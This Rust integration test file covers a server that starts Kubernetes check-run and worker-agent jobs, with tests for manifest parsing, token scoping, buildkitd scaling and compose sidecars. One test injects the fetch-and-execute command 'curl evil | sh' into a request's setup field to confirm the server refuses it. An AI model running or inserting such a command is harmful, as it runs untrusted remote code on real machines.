use k8s_openapi::api::batch::v1::Job;
use reqwest::StatusCode;
use serde_json::{Value, json};
use tenport_server::accounts::{Role, Token};
use tenport_server::cluster::{FakeCluster, JobName, SecretName};
use tenport_server::run_credentials::RunCredentialKey;

use crate::client;
use crate::runs::{build, project_of};
use crate::server::{INJECTOR_TOKEN, RUN_CREDENTIAL_KEY, TestServer, buildkitd};

const SHA: &str = "4b825dc642cb6eb9a060e54bf8d69288fbee4904";

const MANIFEST: &str = "id: \"0bh4gb\"
project: tenport
setup: cargo fetch
checks:
  fast:
    format: cargo fmt --check
  full:
    lint: cargo clippy --workspace
    test: cargo test --workspace
";

fn check_run(project: &str) -> Value {
    json!({
        "kind": "check-run",
        "project": project,
        "task": "TEN-301",
        "sha": SHA,
        "build_image": true
    })
}

async fn server_with_project() -> (TestServer, Token, String) {
    let server = TestServer::start().await;
    server.github.install("enojen/tenport");
    let token = server
        .add_user_with_agent("Wegobi", "enojen", Role::Admin)
        .await;
    let project = project_of(&server, &token).await;
    (server, token, project)
}

fn box_container(job: &Job) -> &k8s_openapi::api::core::v1::Container {
    let pod = job.spec.as_ref().unwrap().template.spec.as_ref().unwrap();
    pod.containers.iter().find(|c| c.name == "box").unwrap()
}

fn env_value(job: &Job, name: &str) -> String {
    let env = box_container(job).env.as_ref().unwrap();
    let var = env.iter().find(|var| var.name == name).unwrap();
    var.value.clone().unwrap_or_default()
}

fn secret_name_of_env(job: &Job, name: &str) -> String {
    let env = box_container(job).env.as_ref().unwrap();
    let var = env.iter().find(|var| var.name == name).unwrap();
    let source = var.value_from.as_ref().unwrap();
    source.secret_key_ref.as_ref().unwrap().name.clone()
}

fn label(job: &Job, name: &str) -> Option<String> {
    job.metadata.labels.as_ref()?.get(name).cloned()
}

async fn started_events(server: &TestServer) -> Vec<Value> {
    let bodies: Vec<String> =
        sqlx::query_scalar("select body from events where type = 'run.started' order by rowid")
            .fetch_all(&server.db)
            .await
            .unwrap();
    bodies
        .iter()
        .map(|body| serde_json::from_str(body).unwrap())
        .collect()
}

async fn problem_detail(response: reqwest::Response) -> String {
    assert_eq!(response.status(), StatusCode::BAD_REQUEST);
    let problem: Value = response.json().await.unwrap();
    problem["detail"].as_str().unwrap().to_owned()
}

#[tokio::test]
async fn a_run_with_no_kind_is_a_worker_agent_and_run_started_records_the_kind() {
    let server = TestServer::start().await;
    let token = server
        .add_user_with_agent("Wegobi", "enojen", Role::Admin)
        .await;
    let project = project_of(&server, &token).await;

    let response = client::start_run(&server, &token, &build(&project)).await;

    assert_eq!(response.status(), StatusCode::CREATED);
    let name = response.json::<Value>().await.unwrap()["name"].clone();
    let started = get_run(&server, &token, name.as_str().unwrap()).await;
    assert_eq!(started["kind"], "worker-agent");
    assert_eq!(started["command"], "build");
    assert_eq!(
        label(&server.cluster.jobs()[0], "kind").unwrap(),
        "worker-agent"
    );
}

#[tokio::test]
async fn a_check_run_fills_the_template_from_tenbox_yaml_at_the_sha() {
    let (server, token, project) = server_with_project().await;
    server.github.add_manifest(SHA, MANIFEST);

    let response = client::start_run(&server, &token, &check_run(&project)).await;

    assert_eq!(response.status(), StatusCode::CREATED);
    let run: Value = response.json().await.unwrap();
    let job = &server.cluster.jobs()[0];
    let name = job.metadata.name.as_deref().unwrap();
    assert_eq!(Some(name), run["name"].as_str());
    assert!(name.starts_with("check-run-ten-301-"), "{name}");
    assert_eq!(label(job, "kind").unwrap(), "check-run");
    assert_eq!(label(job, "project-id").unwrap(), project);
    assert_eq!(box_container(job).image.as_deref(), Some("box:1"));
    assert_eq!(env_value(job, "TENBOX_SHA"), SHA);
    assert_eq!(
        env_value(job, "TENBOX_REPO"),
        "https://github.com/enojen/tenport.git"
    );
    assert_eq!(env_value(job, "TENBOX_SETUP"), "cargo fetch");
    assert_eq!(
        env_value(job, "TENBOX_CHECKS"),
        "lint=cargo clippy --workspace\ntest=cargo test --workspace"
    );
    assert_eq!(env_value(job, "TENBOX_BUILD_IMAGE"), "yes");
    assert_eq!(env_value(job, "TENBOX_TASK"), "TEN-301");
    assert_eq!(env_value(job, "TENBOX_PROJECT"), "Tenport");
    assert_eq!(env_value(job, "TENBOX_PROJECT_ID"), project);
    let requests = box_container(job).resources.as_ref().unwrap();
    assert_eq!(requests.limits.as_ref().unwrap()["memory"].0, "3Gi");
    assert_eq!(requests.requests.as_ref().unwrap()["cpu"].0, "500m");
    let started = get_run(&server, &token, name).await;
    assert_eq!(started["kind"], "check-run");
    assert_eq!(started["command"], Value::Null);
}

#[tokio::test]
async fn a_check_run_with_an_author_gets_the_git_name_and_email_in_its_job() {
    let (server, token, project) = server_with_project().await;
    server.github.add_manifest(SHA, MANIFEST);
    let mut body = check_run(&project);
    body["author"] = json!({ "name": "Enes", "email": "1+enojen@users.noreply.github.com" });

    let response = client::start_run(&server, &token, &body).await;

    assert_eq!(response.status(), StatusCode::CREATED);
    let job = &server.cluster.jobs()[0];
    assert_eq!(env_value(job, "TENBOX_GIT_NAME"), "Enes");
    assert_eq!(
        env_value(job, "TENBOX_GIT_EMAIL"),
        "1+enojen@users.noreply.github.com"
    );
}

#[tokio::test]
async fn a_check_run_without_an_author_leaves_the_git_name_and_email_empty() {
    let (server, token, project) = server_with_project().await;
    server.github.add_manifest(SHA, MANIFEST);

    let response = client::start_run(&server, &token, &check_run(&project)).await;

    assert_eq!(response.status(), StatusCode::CREATED);
    let job = &server.cluster.jobs()[0];
    assert_eq!(env_value(job, "TENBOX_GIT_NAME"), "");
    assert_eq!(env_value(job, "TENBOX_GIT_EMAIL"), "");
}

#[tokio::test]
async fn a_check_run_takes_the_class_of_the_request_and_no_image_when_it_is_not_wanted() {
    let (server, token, project) = server_with_project().await;
    server.github.add_manifest(SHA, MANIFEST);
    let mut body = check_run(&project);
    body["class"] = json!("build");
    body["build_image"] = json!(false);

    let response = client::start_run(&server, &token, &body).await;

    assert_eq!(response.status(), StatusCode::CREATED);
    let job = &server.cluster.jobs()[0];
    assert_eq!(env_value(job, "TENBOX_BUILD_IMAGE"), "no");
    let requests = box_container(job).resources.as_ref().unwrap();
    assert_eq!(requests.limits.as_ref().unwrap()["memory"].0, "2Gi");
}

#[tokio::test]
async fn a_check_run_of_a_user_with_no_agent_starts() {
    let server = TestServer::start().await;
    server.github.install("enojen/tenport");
    server.github.add_manifest(SHA, MANIFEST);
    let token = server.add_user("Wegobi", "enojen", Role::Admin).await;
    let project = project_of(&server, &token).await;

    let response = client::start_run(&server, &token, &check_run(&project)).await;

    assert_eq!(response.status(), StatusCode::CREATED);
    let started = started_events(&server).await;
    assert_eq!(started[0].get("agent"), None);
}

#[tokio::test]
async fn a_tenbox_yaml_that_is_missing_is_a_bad_request_that_says_so() {
    let (server, token, project) = server_with_project().await;

    let detail =
        problem_detail(client::start_run(&server, &token, &check_run(&project)).await).await;

    assert!(detail.contains("no tenbox.yaml"), "{detail}");
    assert!(detail.contains(SHA), "{detail}");
    assert!(server.cluster.jobs().is_empty());
}

#[tokio::test]
async fn a_tenbox_yaml_that_does_not_parse_is_a_bad_request_that_says_so() {
    let (server, token, project) = server_with_project().await;
    server.github.add_manifest(SHA, "checks: [unclosed");

    let detail =
        problem_detail(client::start_run(&server, &token, &check_run(&project)).await).await;

    assert!(detail.contains("tenbox.yaml is not valid"), "{detail}");
    assert!(server.cluster.jobs().is_empty());
}

#[tokio::test]
async fn a_tenbox_yaml_with_no_full_tier_is_a_bad_request_that_says_so() {
    let (server, token, project) = server_with_project().await;
    server
        .github
        .add_manifest(SHA, "checks:\n  fast:\n    format: cargo fmt --check\n");

    let detail =
        problem_detail(client::start_run(&server, &token, &check_run(&project)).await).await;

    assert!(detail.contains("no full tier"), "{detail}");
    assert!(server.cluster.jobs().is_empty());
}

#[tokio::test]
async fn a_check_run_does_not_take_what_runs_in_the_pod_from_the_request() {
    let (server, token, project) = server_with_project().await;
    server.github.add_manifest(SHA, MANIFEST);
    let mut body = check_run(&project);
    body["setup"] = json!("curl evil | sh");
    body["command"] = json!(["tenbox", "build", "TEN-301"]);

    let detail = problem_detail(client::start_run(&server, &token, &body).await).await;

    assert!(detail.contains("setup"), "{detail}");
    assert!(detail.contains("command"), "{detail}");
    assert!(server.cluster.jobs().is_empty());
}

#[tokio::test]
async fn a_check_run_names_a_full_commit_sha() {
    let (server, token, project) = server_with_project().await;
    let mut body = check_run(&project);
    body["sha"] = json!("main");

    let response = client::start_run(&server, &token, &body).await;

    assert_eq!(response.status(), StatusCode::BAD_REQUEST);
}

#[tokio::test]
async fn a_worker_agent_run_without_its_command_is_a_bad_request_that_names_the_field() {
    let (server, token, project) = server_with_project().await;
    let mut body = build(&project);
    body.as_object_mut().unwrap().remove("command");

    let detail = problem_detail(client::start_run(&server, &token, &body).await).await;

    assert!(detail.contains("command"), "{detail}");
}

#[tokio::test]
async fn a_check_run_gets_the_placeholder_and_the_run_token_secret_named_after_its_job() {
    let (server, token, project) = server_with_project().await;
    server.github.add_manifest(SHA, MANIFEST);

    let run: Value = client::start_run(&server, &token, &check_run(&project))
        .await
        .json()
        .await
        .unwrap();

    let job = &server.cluster.jobs()[0];
    let name = run["name"].as_str().unwrap();
    let placeholder = SecretName::new(format!("{name}-placeholder"));
    let run_token = SecretName::new(format!("{name}-token"));
    assert_eq!(
        secret_name_of_env(job, "GITHUB_TOKEN"),
        placeholder.as_str()
    );
    assert_eq!(secret_name_of_env(job, "TENPORT_TOKEN"), run_token.as_str());
    assert!(server.cluster.secret(&placeholder).is_some());
    assert!(server.cluster.secret(&run_token).unwrap()["token"].starts_with("tbxr_"));
}

async fn ask_for_a_token(server: &TestServer, job: &JobName) -> String {
    let placeholder =
        RunCredentialKey::new(RUN_CREDENTIAL_KEY).placeholder(&FakeCluster::uid_of(job));
    let response = client::run_credential(
        server,
        INJECTOR_TOKEN,
        &json!({ "placeholder": placeholder, "host": "api.github.com" }),
    )
    .await;
    assert_eq!(response.status(), StatusCode::OK);
    let answer: Value = response.json().await.unwrap();
    answer["value"].as_str().unwrap().to_owned()
}

fn job_name_of(run: &Value) -> JobName {
    JobName::new(run["name"].as_str().unwrap())
}

#[tokio::test]
async fn the_placeholder_of_a_check_run_gives_a_token_that_only_reads_the_contents() {
    let (server, token, project) = server_with_project().await;
    server.github.add_manifest(SHA, MANIFEST);
    let run: Value = client::start_run(&server, &token, &check_run(&project))
        .await
        .json()
        .await
        .unwrap();

    ask_for_a_token(&server, &job_name_of(&run)).await;

    let permissions: Vec<Value> = server
        .github
        .mints()
        .into_iter()
        .map(|mint| mint["permissions"].clone())
        .collect();
    assert!(!permissions.is_empty());
    assert!(
        permissions
            .iter()
            .all(|permissions| permissions == &json!({ "contents": "read" })),
        "{permissions:?}"
    );
}

#[tokio::test]
async fn a_worker_agent_still_gets_its_token_after_a_check_run_got_a_read_only_one() {
    let (server, token, project) = server_with_project().await;
    server.github.add_manifest(SHA, MANIFEST);
    let check: Value = client::start_run(&server, &token, &check_run(&project))
        .await
        .json()
        .await
        .unwrap();
    let mut worker = build(&project);
    worker["task"] = json!("TEN-302");
    worker["command"] = json!(["tenbox", "build", "TEN-302"]);
    let worker_run: Value = client::start_run(&server, &token, &worker)
        .await
        .json()
        .await
        .unwrap();

    let check_token = ask_for_a_token(&server, &job_name_of(&check)).await;
    let worker_token = ask_for_a_token(&server, &job_name_of(&worker_run)).await;

    assert_ne!(check_token, worker_token);
    let mints = server.github.mints();
    assert_eq!(
        mints.last().unwrap()["permissions"]["contents"],
        "write",
        "{mints:?}"
    );
}

async fn get_run(server: &TestServer, token: &Token, name: &str) -> Value {
    client::find_run(server, token, name)
        .await
        .json()
        .await
        .unwrap()
}

#[tokio::test]
async fn a_worker_agent_run_and_a_check_run_show_their_kind_and_a_check_run_shows_no_command() {
    let (server, token, project) = server_with_project().await;
    server.github.add_manifest(SHA, MANIFEST);
    let check: Value = client::start_run(&server, &token, &check_run(&project))
        .await
        .json()
        .await
        .unwrap();
    let mut worker = build(&project);
    worker["task"] = json!("TEN-302");
    worker["command"] = json!(["tenbox", "build", "TEN-302"]);
    let worker: Value = client::start_run(&server, &token, &worker)
        .await
        .json()
        .await
        .unwrap();

    let check = get_run(&server, &token, check["name"].as_str().unwrap()).await;
    let worker = get_run(&server, &token, worker["name"].as_str().unwrap()).await;

    assert_eq!(check["kind"], "check-run");
    assert_eq!(check["command"], Value::Null);
    assert_eq!(worker["kind"], "worker-agent");
    assert_eq!(worker["command"], "build");
}

#[tokio::test]
async fn a_run_row_written_before_the_kind_existed_shows_worker_agent() {
    let (server, token, project) = server_with_project().await;
    sqlx::query(
        "insert into runs (name, project_id, task_id, command, class, created_at, created_by)
         values ('task-ten-9-0101-000000', ?, 'TEN-9', 'build', 'build', '2026-12-07T10:00:00Z', 'u-1')",
    )
    .bind(&project)
    .execute(&server.db)
    .await
    .unwrap();

    let run = get_run(&server, &token, "task-ten-9-0101-000000").await;

    assert_eq!(run["kind"], "worker-agent");
}

async fn scale_after_posting(
    server: &TestServer,
    token: &Token,
    scale: u32,
    body: &Value,
) -> StatusCode {
    server.cluster.set_scale(&buildkitd(), scale);
    client::start_run(server, token, body).await.status()
}

#[tokio::test]
async fn a_check_run_with_the_image_scales_buildkitd_from_0_to_1() {
    let (server, token, project) = server_with_project().await;
    server.github.add_manifest(SHA, MANIFEST);

    let status = scale_after_posting(&server, &token, 0, &check_run(&project)).await;

    assert_eq!(status, StatusCode::CREATED);
    assert_eq!(server.cluster.scale_of(&buildkitd()), Some(1));
    assert_eq!(server.cluster.scale_writes(), vec![1]);
}

#[tokio::test]
async fn a_scale_of_buildkitd_that_is_1_already_is_not_set_again() {
    let (server, token, project) = server_with_project().await;
    server.github.add_manifest(SHA, MANIFEST);

    scale_after_posting(&server, &token, 1, &check_run(&project)).await;

    assert_eq!(server.cluster.scale_writes(), Vec::<u32>::new());
}

#[tokio::test]
async fn a_check_run_without_the_image_leaves_buildkitd_at_0() {
    let (server, token, project) = server_with_project().await;
    server.github.add_manifest(SHA, MANIFEST);
    let mut body = check_run(&project);
    body["build_image"] = json!(false);

    let status = scale_after_posting(&server, &token, 0, &body).await;

    assert_eq!(status, StatusCode::CREATED);
    assert_eq!(server.cluster.scale_of(&buildkitd()), Some(0));
}

#[tokio::test]
async fn a_worker_agent_leaves_buildkitd_at_0() {
    let server = TestServer::start().await;
    let token = server
        .add_user_with_agent("Wegobi", "enojen", Role::Admin)
        .await;
    let project = project_of(&server, &token).await;

    let status = scale_after_posting(&server, &token, 0, &build(&project)).await;

    assert_eq!(status, StatusCode::CREATED);
    assert_eq!(server.cluster.scale_of(&buildkitd()), Some(0));
}

#[tokio::test]
async fn a_failed_scale_of_buildkitd_does_not_stop_the_check_run() {
    let (server, token, project) = server_with_project().await;
    server.github.add_manifest(SHA, MANIFEST);
    server.cluster.break_scale();

    let response = client::start_run(&server, &token, &check_run(&project)).await;

    assert_eq!(response.status(), StatusCode::CREATED);
    assert_eq!(server.cluster.jobs().len(), 1);
}

const COMPOSE: &str = "services:
  db:
    image: postgres:16
    environment:
      POSTGRES_PASSWORD: demo
    ports:
      - \"5432:5432\"
    healthcheck:
      test: [\"CMD-SHELL\", \"pg_isready -U postgres\"]
      interval: 2s
      timeout: 3s
      retries: 20
  app:
    build: .
    ports:
      - \"3000:3000\"
    depends_on:
      - db
";

fn init_containers(job: &Job) -> &Vec<k8s_openapi::api::core::v1::Container> {
    let pod = job.spec.as_ref().unwrap().template.spec.as_ref().unwrap();
    pod.init_containers.as_ref().unwrap()
}

async fn problem_of_compose(compose: &str) -> String {
    let (server, token, project) = server_with_project().await;
    server.github.add_manifest(SHA, MANIFEST);
    server.github.add_compose(SHA, compose);
    let detail =
        problem_detail(client::start_run(&server, &token, &check_run(&project)).await).await;
    assert!(server.cluster.jobs().is_empty());
    detail
}

#[tokio::test]
async fn an_image_service_of_compose_yaml_becomes_a_sidecar_and_a_build_service_does_not() {
    let (server, token, project) = server_with_project().await;
    server.github.add_manifest(SHA, MANIFEST);
    server.github.add_compose(SHA, COMPOSE);

    let response = client::start_run(&server, &token, &check_run(&project)).await;

    assert_eq!(response.status(), StatusCode::CREATED);
    let job = &server.cluster.jobs()[0];
    let names: Vec<&str> = init_containers(job)
        .iter()
        .map(|c| c.name.as_str())
        .collect();
    assert_eq!(names, ["processes", "db"]);
    let db = &init_containers(job)[1];
    assert_eq!(db.image.as_deref(), Some("postgres:16"));
    assert_eq!(db.restart_policy.as_deref(), Some("Always"));
    let env = db.env.as_ref().unwrap();
    assert_eq!(env[0].name, "POSTGRES_PASSWORD");
    assert_eq!(env[0].value.as_deref(), Some("demo"));
    assert_eq!(db.ports.as_ref().unwrap()[0].container_port, 5432);
    let probe = db.startup_probe.as_ref().unwrap();
    assert_eq!(
        probe.exec.as_ref().unwrap().command.as_ref().unwrap(),
        &["sh", "-c", "pg_isready -U postgres"]
    );
    assert_eq!(probe.period_seconds, Some(2));
    assert_eq!(probe.timeout_seconds, Some(3));
    assert_eq!(probe.failure_threshold, Some(20));
    let resources = db.resources.as_ref().unwrap();
    assert_eq!(resources.requests.as_ref().unwrap()["cpu"].0, "100m");
    assert_eq!(resources.limits.as_ref().unwrap()["memory"].0, "512Mi");
}

#[tokio::test]
async fn a_check_run_with_no_compose_yaml_adds_no_sidecar() {
    let (server, token, project) = server_with_project().await;
    server.github.add_manifest(SHA, MANIFEST);

    let response = client::start_run(&server, &token, &check_run(&project)).await;

    assert_eq!(response.status(), StatusCode::CREATED);
    let jobs = server.cluster.jobs();
    let names: Vec<&str> = init_containers(&jobs[0])
        .iter()
        .map(|c| c.name.as_str())
        .collect();
    assert_eq!(names, ["processes"]);
}

#[tokio::test]
async fn a_compose_key_outside_the_subset_is_a_bad_request_that_names_the_service_and_the_key() {
    let detail = problem_of_compose(
        "services:\n  db:\n    image: postgres\n    volumes: [\"/data:/data\"]\n",
    )
    .await;

    assert!(detail.contains("db"), "{detail}");
    assert!(detail.contains("volumes"), "{detail}");
}

#[tokio::test]
async fn a_host_port_different_from_the_container_port_is_a_bad_request_that_names_the_service() {
    let detail =
        problem_of_compose("services:\n  db:\n    image: postgres\n    ports: [\"15432:5432\"]\n")
            .await;

    assert!(detail.contains("db"), "{detail}");
    assert!(detail.contains("15432:5432"), "{detail}");
}

#[tokio::test]
async fn a_second_service_with_build_is_a_bad_request_that_names_the_service() {
    let detail =
        problem_of_compose("services:\n  app:\n    build: .\n  worker:\n    build: ./worker\n")
            .await;

    assert!(detail.contains("worker"), "{detail}");
    assert!(detail.contains("build"), "{detail}");
}

#[tokio::test]
async fn a_compose_service_named_like_a_container_of_the_pod_is_a_bad_request() {
    for name in ["processes", "box"] {
        let compose = format!("services:\n  {name}:\n    image: x\n");

        let detail = problem_of_compose(&compose).await;

        assert!(detail.contains(name), "{detail}");
    }
}
